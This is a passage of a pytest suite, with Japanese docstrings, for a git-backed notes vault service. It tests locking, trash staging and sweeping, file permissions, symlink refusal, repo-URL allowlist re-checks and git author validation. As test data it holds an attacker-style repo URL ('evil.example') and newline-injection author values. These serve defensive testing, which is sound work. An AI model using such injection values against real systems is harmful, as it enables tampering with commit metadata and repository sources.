            result = real_reset(config)

            def _probe():
                try:
                    with user_lock(config.user):
                        observed['acquired'] = True
                except VaultBusyError:
                    observed['acquired'] = False

            thread = threading.Thread(target=_probe)
            thread.start()
            thread.join(timeout=10)
            return result

        monkeypatch.setattr(vault_api, 'reset_data', _reset_and_probe)

        response = client.delete('/api/vault/config/', **auth_headers)

        assert response.status_code == 204
        assert observed == {'acquired': False}

    def test_lock_file_is_still_there_afterwards(
        self, client, auth_headers, service, vault_config
    ):
        """削除後もロックファイルが残っていることを確認する。"""
        lock_path = vault_config.lock_path

        assert client.delete('/api/vault/config/', **auth_headers).status_code == 204

        assert lock_path.exists()

    def test_test_endpoint_is_locked_too(self, client, auth_headers, vault_config):
        """接続テストもロックの内側で動くことを確認する（鍵を書き出すため）。"""
        generate_deploy_key(vault_config)
        vault_config.save()

        with user_lock(vault_config.user):
            response = client.post('/api/vault/config/test/', **auth_headers)

        assert response.status_code == 409


@pytest.mark.django_db(transaction=True)
class TestVaultWorkspaceDeletionIsCommitBound:
    """ロールバックされた削除ではファイルを消さないことを確認する。

    ``pre_delete`` でその場に消すと、外側の transaction が巻き戻ったときに
    「行は生きているのに clone と鍵だけ消えた」状態になる。
    """

    def test_rollback_leaves_the_content_recoverable_in_trash(self, service, vault_config):
        """巻き戻した削除では実体を失わないことを確認する。

        退避（``os.rename``）は ``pre_delete`` の時点で効くので作業ツリーは
        active 側から消えるが、**実体は ``.trash`` に残るので手で戻せる**。
        ここで ``rmtree`` していると、ロールバックしたのにノートだけ失われる。
        """
        assert vault_config.data_dir.exists()

        class _Rollback(Exception):
            pass

        with pytest.raises(_Rollback):
            with transaction.atomic():
                vault_config.delete()
                raise _Rollback

        assert VaultConfig.objects.filter(user=vault_config.user).exists()
        staged = staged_paths_for_user(vault_config.user_id)
        assert len(staged) == 1
        assert (staged[0] / 'repo' / '.git').exists()

    def test_commit_removes_the_workspace(self, service, vault_config):
        """commit された削除では作業領域も退避物も消えることを確認する。"""
        data_dir = vault_config.data_dir

        with transaction.atomic():
            vault_config.delete()

        assert not VaultConfig.objects.filter(user=vault_config.user).exists()
        assert not data_dir.exists()
        assert staged_paths_for_user(vault_config.user_id) == []


class TestVaultTrashSweep:
    """``.trash`` に取り残された退避物の回収を検証する。

    退避物には**平文の Deploy Key と vault 全文**が入っている。実削除が
    失敗したままログだけで終わらせない、という担保。
    """

    def _stage_real(self, vault_env, user_id, *, name: str = 'repo') -> Path:
        """実際に ``stage_for_removal`` を通して退避物を作る。

        ``os.utime`` で mtime を捏造しないのが肝。``os.rename`` は inode の
        mtime を更新しないので、**中身が古いまま退避されたばかりの作業ツリー**
        という実際の状態を再現する。
        """
        source = Path(settings.VAULT_DATA_DIR) / str(user_id) / name
        source.mkdir(parents=True, exist_ok=True)
        (source / 'id_key').write_text('PRIVATE\n', encoding='utf-8')
        # rename では引き継がれる「古い mtime」を明示的に作る
        old = (timezone.now() - timedelta(days=30)).timestamp()
        os.utime(source, (old, old))
        staged = stage_for_removal(source, user_id=user_id)
        assert staged is not None
        return staged

    def test_freshly_staged_entries_survive_the_sweep(self, vault_env, user):
        """退避した直後のものは cron の掃除で消えないことを確認する。

        保持判定に mtime を使うと、``os.rename`` が mtime を更新しないせいで
        「退避直後なのに 24 時間超」と誤判定して即消え、ロールバック復旧が
        成立しなくなる。
        """
        staged = self._stage_real(vault_env, user.id)

        removed = sweep_stale_trash()

        assert removed == 0
        assert staged.exists()

    def test_removes_entries_older_than_the_retention(self, vault_env, user):
        """猶予を過ぎたものは消すことを確認する。"""
        staged = self._stage_real(vault_env, user.id)

        removed = sweep_stale_trash(timedelta(hours=24), now=timezone.now() + timedelta(days=2))

        assert removed == 1
        assert not staged.exists()

    def test_stale_sweep_skips_a_busy_user(self, vault_env, user):
        """持ち主のロックが取れないエントリは触らないことを確認する。

        まだ commit していない退避物（ロールバックすれば復旧に使う）を
        横から消さないため。
        """
        staged = self._stage_real(vault_env, user.id)

        with user_lock_by_id(user.id):
            removed = sweep_stale_trash(
                timedelta(hours=24), now=timezone.now() + timedelta(days=2)
            )

        assert removed == 0
        assert staged.exists()

    def test_user_sweep_only_touches_its_own_entries(self, vault_env, user, other_user):
        """自分の分だけを消し、他ユーザーの退避物には触らないことを確認する。"""
        mine = self._stage_real(vault_env, user.id)
        theirs = self._stage_real(vault_env, other_user.id)

        removed = sweep_user_trash(user.id, now=timezone.now() + timedelta(days=2))

        assert removed == 1
        assert not mine.exists()
        assert theirs.exists()

    def test_user_sweep_keeps_fresh_entries_for_recovery(self, vault_env, user):
        """退避したばかりの自分の分は消さないことを確認する。

        設定変更がロールバックした直後に同期しても、復旧に使う退避物を
        自分で消してしまわないため。判定は名前の stamp で行い、rename で
        古いまま残る mtime には頼らない。
        """
        staged = self._stage_real(vault_env, user.id)

        removed = sweep_user_trash(user.id)

        assert removed == 0
        assert staged.exists()

    def test_entries_without_a_parsable_stamp_are_left_alone(self, vault_env, user):
        """名前から退避時刻が取れないエントリは、古い mtime でも消さないことを確認する。"""
        trash = trash_root()
        trash.mkdir(parents=True, exist_ok=True)
        legacy = trash / f'{user.id}-legacy'
        legacy.mkdir()
        old = (timezone.now() - timedelta(days=30)).timestamp()
        os.utime(legacy, (old, old))

        assert sweep_stale_trash(now=timezone.now() + timedelta(days=2)) == 0
        assert legacy.exists()

    def test_is_a_no_op_without_a_trash_directory(self, vault_env):
        """``.trash`` が無ければ何もしないことを確認する。"""
        assert sweep_stale_trash() == 0
        assert sweep_user_trash('nobody') == 0

    def test_sync_sweeps_only_the_callers_leftovers(
        self, service, user, other_user, vault_env
    ):
        """同期は自分の残骸だけを回収することを確認する。

        他ユーザーの分まで消すと、別リクエストが commit 前に退避したものを
        横から奪ってしまう。
        """
        mine = self._stage_real(vault_env, user.id, name='old-repo')
        theirs = self._stage_real(vault_env, other_user.id, name='old-repo')
        fresh = self._stage_real(vault_env, user.id, name='fresh-repo')
        # 自分の古い退避物だけが対象。名前の stamp を猶予超過に書き換えて「古い」状態を作る
        parts = mine.name.split(TRASH_NAME_SEPARATOR)
        parts[2] = '20200101000000'
        aged = mine.with_name(TRASH_NAME_SEPARATOR.join(parts))
        mine.rename(aged)

        sync_and_index(service, embed=False)

        assert not aged.exists()
        assert theirs.exists()
        assert fresh.exists()

    def test_management_command_reports_the_count(self, vault_env, user):
        """``vault_trash_sweep`` が件数だけを出すことを確認する。"""
        self._stage_real(vault_env, user.id)
        out = StringIO()

        call_command('vault_trash_sweep', '--max-age-hours', '0', stdout=out)

        assert 'removed=1' in out.getvalue()

    def test_management_command_honours_the_max_age(self, vault_env, user):
        """``--max-age-hours`` で猶予を変えられることを確認する。"""
        staged = self._stage_real(vault_env, user.id)
        out = StringIO()

        call_command('vault_trash_sweep', stdout=out)

        assert 'removed=0' in out.getvalue()
        assert staged.exists()

    def test_trash_directory_is_private(self, vault_env, user):
        """``.trash`` が 0700 で作られることを確認する（平文の鍵が入るため）。"""
        self._stage_real(vault_env, user.id)

        assert stat.S_IMODE(trash_root().stat().st_mode) == 0o700

    def test_refuses_a_symlinked_trash_root(self, vault_env, tmp_path, user):
        """``.trash`` 自体が symlink なら掃除を拒否することを確認する。"""
        outside = tmp_path / 'outside-trash'
        outside.mkdir()
        trash_root().parent.mkdir(parents=True, exist_ok=True)
        try:
            trash_root().symlink_to(outside, target_is_directory=True)
        except (OSError, NotImplementedError):
            pytest.skip('symlink is not supported in this environment')

        with pytest.raises(VaultError, match='symlink'):
            sweep_stale_trash()

    def test_removes_a_symlink_left_in_the_trash(self, vault_env, tmp_path, user):
        """``.trash`` に紛れた symlink そのものを消せることを確認する。

        リンク先で封じ込めを判定すると「外を指しているので触れない」となり、
        退会処理が永久に失敗する。
        """
        outside = tmp_path / 'link-target'
        outside.mkdir()
        trash = trash_root()
        trash.mkdir(parents=True, exist_ok=True)
        entry = trash / f'{user.id}__repo__20200101000000__abcd1234'
        try:
            entry.symlink_to(outside, target_is_directory=True)
        except (OSError, NotImplementedError):
            pytest.skip('symlink is not supported in this environment')

        removed = sweep_user_trash(user.id)

        assert removed == 1
        assert not entry.is_symlink()
        assert outside.exists()


class TestResetDataIsAllOrNothing:
    """途中まで退避して失敗した状態を残さないことを確認する。"""

    def test_restores_earlier_moves_when_a_later_one_fails(
        self, service, vault_config, monkeypatch
    ):
        """2 つ目の退避で失敗したら 1 つ目を元に戻すことを確認する。

        clone だけ ``.trash`` に移って DB はロールバック、という食い違いを
        残さない。
        """
        calls = {'n': 0}
        real_stage = vault_services.stage_for_removal

        def _fail_on_second(path, *, user_id):
            calls['n'] += 1
            if calls['n'] == 2:
                raise VaultError('cannot move ssh')
            return real_stage(path, user_id=user_id)

        monkeypatch.setattr(vault_services, 'stage_for_removal', _fail_on_second)
        generate_deploy_key(vault_config)
        vault_config.save()
        VaultService(vault_config)._prepare_ssh_command()

        with pytest.raises(VaultError):
            reset_data(vault_config)

        # 1 つ目（clone）が元の場所へ戻っている
        assert (vault_config.clone_dir / '.git').exists()
        assert staged_paths_for_user(vault_config.user_id) == []

    def test_stages_the_data_dir_itself_too(self, service, vault_config):
        """clone / ssh を抜いた残りも置き去りにしないことを確認する。"""
        (vault_config.data_dir / 'stray.txt').write_text('x', encoding='utf-8')

        reset_data(vault_config)

        assert not vault_config.data_dir.exists()


class TestVaultConfigDeleteFailureIsVisible:
    """作業領域を消せなかったときに、設定だけ消えないことを確認する。"""

    def test_returns_502_when_the_workspace_survives_the_delete(
        self, client, auth_headers, service, vault_config, user, monkeypatch
    ):
        """削除後に作業領域が残っていたら 502 にすることを確認する。

        signal 側は cascade を止めないために失敗を握りつぶすので、API 側で
        実際に消えたかを確かめないと「204 なのに平文の鍵が残る」になる。
        """
        # reset_data を何もしない実装に差し替えて「消えなかった」状況を作る
        monkeypatch.setattr(
            vault_api, 'reset_data', lambda config: {'notes': 0, 'sync_states': 0, 'moved': []}
        )
        monkeypatch.setattr(vault_signals, 'stage_workspace_for_removal', lambda user_id: None)

        response = client.delete('/api/vault/config/', **auth_headers)

        assert response.status_code == 502
        assert response.json()['detail'] == 'failed to remove vault workspace'
        assert VaultConfig.objects.filter(user=user).exists()
        assert vault_config.data_dir.exists()

    def test_restores_the_workspace_when_the_delete_rolls_back(
        self, client, auth_headers, service, vault_config, user, monkeypatch
    ):
        """502 でロールバックしたとき、退避済みの clone と鍵を元に戻すことを確認する。

        退避（``os.rename``）は DB のロールバックでは戻らない。戻さないと
        「設定行は残っているのに clone だけ ``.trash`` にある」状態になり、
        利用者から見て vault が壊れる。
        """
        generate_deploy_key(vault_config)
        vault_config.save()
        VaultService(vault_config)._prepare_ssh_command()
        # data_dir を消せなかった状況を作る（signal 側も何もしない）
        monkeypatch.setattr(vault_signals, 'stage_workspace_for_removal', lambda user_id: None)
        real_reset = vault_api.reset_data

        def _reset_but_leave_the_dir(config):
            result = real_reset(config)
            # 退避後に data_dir を作り直して「消えていない」状態にする
            config.data_dir.mkdir(parents=True, exist_ok=True)
            return result

        monkeypatch.setattr(vault_api, 'reset_data', _reset_but_leave_the_dir)

        response = client.delete('/api/vault/config/', **auth_headers)

        assert response.status_code == 502
        assert VaultConfig.objects.filter(user=user).exists()
        assert (vault_config.clone_dir / '.git').exists()
        assert (vault_config.ssh_dir / 'id_key').is_file()
        assert staged_paths_for_user(vault_config.user_id) == []

    def test_returns_502_and_keeps_the_config(
        self, client, auth_headers, service, vault_config, user, monkeypatch
    ):
        """退避に失敗したら 502 を返し、設定行を残すことを確認する。

        設定だけ消すと ``<VAULT_DATA_DIR>/<user.id>/`` の平文 Deploy Key が
        持ち主不明のまま残る。
        """
        monkeypatch.setattr(
            vault_api, 'reset_data', lambda config: (_ for _ in ()).throw(VaultError('nope'))
        )

        response = client.delete('/api/vault/config/', **auth_headers)

        assert response.status_code == 502
        assert response.json()['detail'] == 'failed to remove vault workspace'
        assert VaultConfig.objects.filter(user=user).exists()
        assert vault_config.data_dir.exists()

    def test_put_returns_502_when_the_reset_fails(
        self, client, auth_headers, service, vault_config, user, monkeypatch
    ):
        """repo 変更時の reset に失敗したら 502 で設定を変えないことを確認する。"""
        monkeypatch.setattr(
            vault_api, 'reset_data', lambda config: (_ for _ in ()).throw(VaultError('nope'))
        )
        original_repo_url = vault_config.repo_url

        response = client.put(
            '/api/vault/config/',
            data=json.dumps(
                {'repo_url': 'git@github.com:example/other.git', 'branch': 'main'}
            ),
            content_type='application/json',
            **auth_headers,
        )

        assert response.status_code == 502
        vault_config.refresh_from_db()
        assert vault_config.repo_url == original_repo_url


class TestReadPathsDoNotMaterialiseTheKey:
    """ロック外で走る読み出しが平文鍵を作り直さないことを確認する。

    ``DELETE /config/`` の直後に読み出しが走ると、古い config を握ったまま
    ``ssh/id_key`` を書き戻して、消したはずの秘密鍵を ``.trash`` の外へ
    復活させてしまう。鍵の書き出しはリモート操作のときだけにする。
    """

    def _forget_key_file(self, service) -> Path:
        """鍵をまだディスクに出していない状態にする。"""
        key_path = service.config.ssh_dir / 'id_key'
        shutil.rmtree(service.config.ssh_dir, ignore_errors=True)
        service._ssh_command = None
        return key_path

    @pytest.fixture
    def keyed_service(self, service, vault_config):
        """鍵を保存済みのサービス（ファイルはまだ書き出していない）。"""
        generate_deploy_key(vault_config)
        vault_config.save()
        return VaultService(vault_config)

    def test_read_note_does_not_write_the_key(self, keyed_service):
        """``read_note``（内部で git log を叩く）が鍵を書き出さないことを確認する。"""
        key_path = self._forget_key_file(keyed_service)

        keyed_service.read_note('40_Knowledge/sample.md')

        assert not key_path.exists()

    def test_list_tree_does_not_write_the_key(self, keyed_service):
        """ツリー表示が鍵を書き出さないことを確認する。"""
        key_path = self._forget_key_file(keyed_service)

        keyed_service.list_tree()

        assert not key_path.exists()

    def test_head_info_does_not_write_the_key(self, keyed_service):
        """``head_info``（git log）が鍵を書き出さないことを確認する。"""
        key_path = self._forget_key_file(keyed_service)

        assert keyed_service.head_info()[0]
        assert not key_path.exists()

    def test_remote_operations_still_write_the_key(self, keyed_service):
        """fetch などのリモート操作では従来どおり書き出すことを確認する。"""
        key_path = self._forget_key_file(keyed_service)

        keyed_service.pull()

        assert key_path.is_file()


class TestConnectionTestRechecksAfterTheLock:
    def test_returns_409_when_the_config_was_deleted(
        self, client, auth_headers, service, vault_config, user, monkeypatch
    ):
        """ロック待ちの間に設定が消えていたら 409 にすることを確認する。

        古い config のまま進むと、削除済みユーザーの作業領域と平文鍵を
        作り直してしまう。ロック取得前の読み出しは古い行を返し、DB からは
        既に消えている、という競合を再現する。
        """
        generate_deploy_key(vault_config)
        vault_config.save()
        data_dir = vault_config.data_dir
        stale = VaultConfig.objects.get(user=user)
        VaultConfig.objects.filter(user=user).delete()
        shutil.rmtree(data_dir, ignore_errors=True)
        monkeypatch.setattr(vault_api, 'get_vault_config', lambda auth_user: stale)

        response = client.post('/api/vault/config/test/', **auth_headers)

        assert response.status_code == 409
        assert response.json()['detail'] == 'vault not configured'
        # 削除済みユーザーの作業領域と平文鍵を作り直していない
        assert not data_dir.exists()


class TestTrashEntryNaming:
    def test_rejects_a_name_containing_the_separator(self, vault_env, user):
        """区切り文字を含む名前は退避できないことを確認する。

        そのまま使うと名前を分解できず、持ち主も退避時刻も読めない退避物に
        なって cron の掃除から漏れる。
        """
        source = Path(settings.VAULT_DATA_DIR) / str(user.id) / f'we{TRASH_NAME_SEPARATOR}ird'
        source.mkdir(parents=True)

        with pytest.raises(VaultError, match='__'):
            stage_for_removal(source, user_id=user.id)

        assert source.exists()


class TestStaleSweepDoesNotCreateLockFiles:
    def test_leaves_no_new_lock_file_for_an_unknown_owner(self, vault_env, user, other_user):
        """掃除がロックファイルを増やさないことを確認する。

        ``.locks/`` にファイルを作りながら舐めると、退会済み利用者の分まで
        残り続ける。
        """
        source = Path(settings.VAULT_DATA_DIR) / str(other_user.id) / 'repo'
        source.mkdir(parents=True)
        stage_for_removal(source, user_id=other_user.id)
        locks_dir = Path(settings.VAULT_DATA_DIR) / '.locks'

        removed = sweep_stale_trash(timedelta(hours=24), now=timezone.now() + timedelta(days=2))

        assert removed == 1
        assert not locks_dir.exists() or list(locks_dir.iterdir()) == []

    def test_still_skips_an_owner_holding_the_lock(self, vault_env, user):
        """ロックを握っている利用者の分は飛ばすことを確認する。"""
        source = Path(settings.VAULT_DATA_DIR) / str(user.id) / 'repo'
        source.mkdir(parents=True)
        staged = stage_for_removal(source, user_id=user.id)

        with user_lock_by_id(user.id):
            removed = sweep_stale_trash(
                timedelta(hours=24), now=timezone.now() + timedelta(days=2)
            )

        assert removed == 0
        assert staged.exists()


class TestVaultLockFilePermissions:
    def test_lock_dir_and_file_are_private(self, vault_config):
        """``.locks`` が 0700、ロックファイルが 0600 であることを確認する。"""
        with user_lock(vault_config.user):
            lock_path = vault_config.lock_path
            assert stat.S_IMODE(lock_path.stat().st_mode) == 0o600
            assert stat.S_IMODE(lock_path.parent.stat().st_mode) == 0o700

    def test_tightens_an_existing_loose_lock_file(self, vault_config):
        """古い実行が緩いモードで作ったロックファイルを締め直すことを確認する。"""
        lock_path = vault_config.lock_path
        lock_path.parent.mkdir(parents=True, exist_ok=True)
        lock_path.touch()
        lock_path.chmod(0o644)
        lock_path.parent.chmod(0o755)

        with user_lock(vault_config.user):
            pass

        assert stat.S_IMODE(lock_path.stat().st_mode) == 0o600
        assert stat.S_IMODE(lock_path.parent.stat().st_mode) == 0o700


class TestVaultWorkspaceCleanupOnUserDeletion:
    """利用者を消したら平文の鍵と clone も消えることを確認する。

    ``VaultConfig`` は cascade で消えるため、行が残っていないと
    ``<VAULT_DATA_DIR>/<user.id>/`` が誰のものか後から辿れない。
    """

    def _with_key(self, vault_config):
        """鍵を書き出した状態にして data_dir を返す。"""
        generate_deploy_key(vault_config)
        vault_config.save()
        VaultService(vault_config)._prepare_ssh_command()
        assert (vault_config.data_dir / 'ssh' / 'id_key').is_file()
        return vault_config.data_dir

    def test_data_dir_is_removed_when_the_config_is_deleted(
        self, service, vault_config, django_capture_on_commit_callbacks
    ):
        """VaultConfig の削除が commit されたら作業領域ごと消えることを確認する。"""
        data_dir = self._with_key(vault_config)

        with django_capture_on_commit_callbacks(execute=True):
            vault_config.delete()

        assert not data_dir.exists()

    def test_data_dir_is_removed_when_the_user_is_deleted(
        self, service, vault_config, user, django_capture_on_commit_callbacks
    ):
        """ユーザー削除でも（cascade 経由で）作業領域が消えることを確認する。"""
        data_dir = self._with_key(vault_config)

        with django_capture_on_commit_callbacks(execute=True):
            user.delete()

        assert not data_dir.exists()

    def test_content_is_staged_before_commit_not_destroyed(
        self, service, vault_config, django_capture_on_commit_callbacks
    ):
        """commit 前は ``.trash`` へ退避されているだけであることを確認する。

        ``os.rename`` は即座に効くので active 側からは消えるが、実体は残る。
        ここで ``rmtree`` してしまうと、後続の DB 失敗でロールバックしたときに
        作業ツリーだけが戻らない。
        """
        data_dir = self._with_key(vault_config)

        with django_capture_on_commit_callbacks(execute=False):
            vault_config.delete()
            assert not data_dir.exists()
            staged = staged_paths_for_user(vault_config.user_id)
            assert len(staged) == 1
            assert (staged[0] / 'ssh' / 'id_key').is_file()

        # commit していないので退避物はまだ残っている
        assert staged_paths_for_user(vault_config.user_id)

    def test_staged_content_is_purged_after_commit(
        self, service, vault_config, django_capture_on_commit_callbacks
    ):
        """commit 後は ``.trash`` からも消えることを確認する。"""
        self._with_key(vault_config)

        with django_capture_on_commit_callbacks(execute=True):
            vault_config.delete()

        assert staged_paths_for_user(vault_config.user_id) == []

    def test_lock_file_survives_the_deletion(
        self, service, vault_config, django_capture_on_commit_callbacks
    ):
        """作業領域を消してもロックファイルは残ることを確認する。

        ロックが道連れになると、保持中でも別リクエストが同じパスに新しい
        inode を作ってロックを取れてしまう。
        """
        lock_path = vault_config.lock_path
        lock_path.parent.mkdir(parents=True, exist_ok=True)
        lock_path.touch()
        self._with_key(vault_config)

        with django_capture_on_commit_callbacks(execute=True):
            vault_config.delete()

        assert lock_path.exists()

    def test_purge_helper_removes_the_workspace(self, service, vault_config, user):
        """アカウント物理削除の経路が作業領域を消すことを確認する。"""
        generate_deploy_key(vault_config)
        vault_config.save()
        VaultService(vault_config)._prepare_ssh_command()
        data_dir = vault_config.data_dir

        assert purge_vault_workspace(user)[0] is True
        assert not data_dir.exists()

    def test_purge_helper_is_a_no_op_without_config(self, user, vault_env):
        """設定の無いユーザーでは何もしないことを確認する。"""
        assert purge_vault_workspace(user)[0] is False


class TestBlobUrlTemplateSafety:
    """テンプレートの置換子で 500 にならないことを確認する。"""

    @pytest.mark.parametrize(
        'template',
        [
            'https://example.com/{oops}/{path}',
            'https://example.com/{}/{path}',
            'https://example.com/{0}/{path}',
            'https://example.com/{path}}',
        ],
    )
    def test_rejects_unknown_placeholders(self, template):
        """{branch} / {path} 以外の波括弧を拒否することを確認する。"""
        with pytest.raises(VaultConfigError):
            validate_github_blob_url(template)

    def test_render_uses_plain_replacement(self):
        """展開が str.format ではなく単純置換であることを確認する。"""
        rendered = render_blob_url(
            'https://x/{branch}/{path}?plain=1', branch='main', path='a%20b.md'
        )

        assert rendered == 'https://x/main/a%20b.md?plain=1'

    def test_render_returns_empty_for_empty_template(self):
        """テンプレートが空なら空文字を返すことを確認する。"""
        assert render_blob_url('', branch='main', path='a.md') == ''

    def test_stored_template_cannot_break_the_api(self, client, auth_headers, indexed_vault):
        """壊れた置換子が DB に入っていても 500 にならないことを確認する。

        検証をすり抜けた古い値が残っていても、単純置換なので例外にならない。
        """
        config = indexed_vault.config
        config.github_blob_url = 'https://example.com/{oops}/{path}'
        config.save(update_fields=['github_blob_url'])

        assert client.get('/api/vault/status/', **auth_headers).status_code == 200
        assert client.get('/api/vault/tree/', **auth_headers).status_code == 200
        assert client.get('/api/vault/search/', {'q': 'alpha'}, **auth_headers).status_code == 200
        note = client.get(
            '/api/vault/notes/', {'path': '40_Knowledge/sample.md'}, **auth_headers
        )
        assert note.status_code == 200
        assert '{oops}' in note.json()['github_url']


class TestStoredRepoUrlIsRevalidated:
    """DB に残った値をそのまま git に渡さないことを確認する。

    allowlist は後から狭められるし、DB を直接書き換えられることもある。保存時に
    通ったかどうかと、いま使ってよいかは別。
    """

    @pytest.fixture
    def disallowed_config(self, user, vault_env, bare_repo):
        """ORM 直接で allowlist 外の repo_url を保存した設定。"""
        config = make_vault_config(user, str(bare_repo))
        generate_deploy_key(config)
        config.repo_url = 'git@evil.example:owner/repo.git'
        config.save()
        return config

    def test_get_vault_service_rejects_a_disallowed_url(self, disallowed_config, user):
        """サービス生成の時点で弾くことを確認する。"""
        with pytest.raises(VaultConfigError, match='no longer allowed'):
            get_vault_service(user)

    @pytest.mark.parametrize(
        'method,path',
        [
            ('post', '/api/vault/sync/'),
            ('post', '/api/vault/capture/'),
            ('get', '/api/vault/tree/'),
            ('get', '/api/vault/search/?q=x'),
        ],
    )
    def test_api_returns_400_for_a_disallowed_url(
        self, client, auth_headers, disallowed_config, method, path
    ):
        """git を起動する API が 400 になることを確認する。"""
        if method == 'post':
            response = client.post(
                path, data='{}', content_type='application/json', **auth_headers
            )
        else:
            response = client.get(path, **auth_headers)

        assert response.status_code == 400
        assert 'no longer allowed' in response.json()['detail']

    def test_connection_test_returns_400_for_a_disallowed_url(
        self, client, auth_headers, disallowed_config
    ):
        """接続テストも 400 になることを確認する（ls-remote を打たせない）。"""
        response = client.post('/api/vault/config/test/', **auth_headers)

        assert response.status_code == 400
        assert 'no longer allowed' in response.json()['detail']

    def test_local_paths_need_the_escape_hatch(self, user, vault_env, bare_repo, settings):
        """ローカルパスは VAULT_ALLOW_LOCAL_REPOS が真のときだけ通ることを確認する。"""
        make_vault_config(user, str(bare_repo))

        assert get_vault_service(user).repo_url == str(bare_repo)

        settings.VAULT_ALLOW_LOCAL_REPOS = False
        with pytest.raises(VaultConfigError):
            get_vault_service(user)

    def test_status_still_answers_for_a_disallowed_url(
        self, client, auth_headers, disallowed_config
    ):
        """status だけは 200 のまま返ることを確認する（契約 §1）。"""
        response = client.get('/api/vault/status/', **auth_headers)

        assert response.status_code == 200
        assert response.json()['configured'] is True


class TestGithubBlobUrlRoundTrip:
    """GET の導出値をそのまま PUT で返しても、明示指定として固定しないことを確認する。"""

    def _put(self, client, headers, **overrides):
        payload = {
            'repo_url': 'git@github.com:example/vault.git',
            'branch': 'main',
            'inbox_dir': '00_Inbox',
            'index_exclude_dirs': None,
            'github_blob_url': '',
        }
        payload.update(overrides)
        return client.put(
            '/api/vault/config/',
            data=json.dumps(payload),
            content_type='application/json',
            **headers,
        )

    def test_echoed_derived_value_is_not_stored(self, client, auth_headers, vault_env, db, user):
        """導出値をそのまま送り返したら空として保存することを確認する。"""
        derived = client.put(
            '/api/vault/config/',
            data=json.dumps(
                {'repo_url': 'git@github.com:example/vault.git', 'branch': 'main'}
            ),
            content_type='application/json',
            **auth_headers,
        ).json()['github_blob_url']

        self._put(client, auth_headers, github_blob_url=derived)

        assert VaultConfig.objects.get(user=user).github_blob_url == ''

    def test_link_follows_a_later_repo_change(self, client, auth_headers, vault_env, db):
        """導出値を送り返した後に repo_url を変えても、リンクが追随することを確認する。"""
        derived = self._put(client, auth_headers).json()['github_blob_url']
        self._put(client, auth_headers, github_blob_url=derived)

        moved = self._put(
            client,
            auth_headers,
            repo_url='git@github.com:example/moved.git',
            github_blob_url=derived,
        ).json()

        assert moved['github_blob_url'] == (
            'https://github.com/example/moved/blob/{branch}/{path}?plain=1'
        )

    def test_a_genuinely_custom_template_is_kept(self, client, auth_headers, vault_env, db, user):
        """導出値と違うテンプレートは明示指定として保存することを確認する。"""
        custom = 'https://github.com/example/vault/blob/{branch}/{path}'

        self._put(client, auth_headers, github_blob_url=custom)

        assert VaultConfig.objects.get(user=user).github_blob_url == custom


class TestGitAuthorDefaults:
    def test_default_email_passes_validation(self):
        """既定のメールアドレスが検証を通ることを確認する。

        以前の既定 ``vault-web@localhost`` はドメインにドットが無く、
        author を省略した保存が 400 になっていた。
        """
        assert validate_git_author_email(DEFAULT_GIT_AUTHOR_EMAIL) == DEFAULT_GIT_AUTHOR_EMAIL
        assert validate_git_author_name(DEFAULT_GIT_AUTHOR_NAME) == DEFAULT_GIT_AUTHOR_NAME

    def test_put_without_author_fields_succeeds(self, client, auth_headers, vault_env, db, user):
        """author 項目を省略した PUT が 200 になることを確認する。"""
        response = client.put(
            '/api/vault/config/',
            data=json.dumps({'repo_url': 'git@github.com:example/vault.git', 'branch': 'main'}),
            content_type='application/json',
            **auth_headers,
        )

        assert response.status_code == 200
        assert response.json()['git_author_email'] == DEFAULT_GIT_AUTHOR_EMAIL

    def test_omitted_author_keeps_the_existing_value(
        self, client, auth_headers, vault_env, db, user
    ):
        """送られなかった author 項目は既存値を維持することを確認する。"""
        make_vault_config(
            user,
            'git@github.com:example/vault.git',
            git_author_name='既存の名前',
            git_author_email='existing@example.com',
        )

        data = client.put(
            '/api/vault/config/',
            data=json.dumps({'repo_url': 'git@github.com:example/vault.git', 'branch': 'main'}),
            content_type='application/json',
            **auth_headers,
        ).json()

        assert data['git_author_name'] == '既存の名前'
        assert data['git_author_email'] == 'existing@example.com'

    def test_invalid_stored_author_is_replaced_by_the_default(
        self, client, auth_headers, vault_env, db, user
    ):
        """検証を通らない既存値は 400 にせず既定値へ置き換えることを確認する。

        古い既定 ``vault-web@localhost`` が入ったままの環境で、author を触らない
        保存が通らなくなるのを避ける。
        """
        make_vault_config(
            user, 'git@github.com:example/vault.git', git_author_email='vault-web@localhost'
        )

        response = client.put(
            '/api/vault/config/',
            data=json.dumps({'repo_url': 'git@github.com:example/vault.git', 'branch': 'main'}),
            content_type='application/json',
            **auth_headers,
        )

        assert response.status_code == 200
        assert response.json()['git_author_email'] == DEFAULT_GIT_AUTHOR_EMAIL

    def test_an_explicitly_sent_invalid_author_is_still_rejected(
        self, client, auth_headers, vault_env, db
    ):
        """送られた値が不正なときは黙って直さず 400 にすることを確認する。"""
        response = client.put(
            '/api/vault/config/',
            data=json.dumps(
                {
                    'repo_url': 'git@github.com:example/vault.git',
                    'branch': 'main',
                    'git_author_email': 'not-an-email',
                }
            ),
            content_type='application/json',
            **auth_headers,
        )

        assert response.status_code == 400


class TestGitAuthorValidation:
    @pytest.mark.parametrize('name', ['vault-web', '山田 太郎', "O'Brien"])
    def test_accepts_ordinary_names(self, name):
        """通常の表示名を受け付けることを確認する。"""
        assert validate_git_author_name(name) == name

    @pytest.mark.parametrize(
        'name', ['a<b', 'a>b', 'line\nbreak', 'tab\there', '', 'x' * 101]
    )
    def test_rejects_ident_breaking_names(self, name):
        """git の ident 行を壊す文字と長すぎる名前を拒否することを確認する。"""
        with pytest.raises(VaultConfigError):
            validate_git_author_name(name)

    @pytest.mark.parametrize('email', ['a@example.com', 'vault-web@sub.example.co.jp'])
    def test_accepts_ordinary_emails(self, email):
        """通常のメールアドレスを受け付けることを確認する。"""
        assert validate_git_author_email(email) == email

    @pytest.mark.parametrize(
        'email',
        ['a@b', 'no-at-sign', 'a b@example.com', '<a@example.com>', 'a@exa\nmple.com', ''],
    )
    def test_rejects_malformed_emails(self, email):
        """形式が壊れたメールアドレスを拒否することを確認する。"""
        with pytest.raises(VaultConfigError):
            validate_git_author_email(email)

    def test_strips_surrounding_whitespace(self):
        """前後の空白・改行は落として受け付けることを確認する（保存値には残さない）。"""
        assert validate_git_author_email('  a@example.com\n') == 'a@example.com'
        assert validate_git_author_name('  vault-web  ') == 'vault-web'

    def test_api_rejects_unsafe_author_fields(self, client, auth_headers, vault_env, db):
        """PUT /config/ が author の不正値を 400 にすることを確認する。"""
        payload = {
            'repo_url': 'git@github.com:example/vault.git',
            'branch': 'main',
            'git_author_name': 'bad\nname',
            'git_author_email': 'vault-web@example.com',
            'inbox_dir': '00_Inbox',
